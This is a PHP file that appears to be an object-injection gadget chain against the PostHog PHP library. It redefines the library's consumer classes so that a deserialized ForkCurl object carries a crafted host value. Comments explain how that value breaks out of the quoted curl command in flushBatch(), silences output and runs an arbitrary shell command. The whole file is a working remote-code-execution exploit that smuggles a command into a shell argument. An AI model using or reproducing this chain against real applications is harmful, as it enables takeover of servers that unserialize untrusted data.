<?php

namespace PostHog
{
    class Consumer
    {
        protected $options = [];
        protected $apiKey = 'x';
    }

    class QueueConsumer extends Consumer
    {
        protected $queue;
        protected $host;

        public function __construct($command)
        {
            // One message, so that flush() sends a batch. Old releases read the two library keys.
            $this->queue = [['event' => 'x', 'library' => 'x', 'library_version' => 'x']];
            // flushBatch() puts the host between single quotes in a curl command line.
            // The quote is closed, curl is silenced and the rest of the line is commented out.
            $this->host = "'>/dev/null 2>&1;" . $command . ' #';
        }
    }
}

namespace PostHog\Consumer
{
    class ForkCurl extends \PostHog\QueueConsumer
    {
    }
}
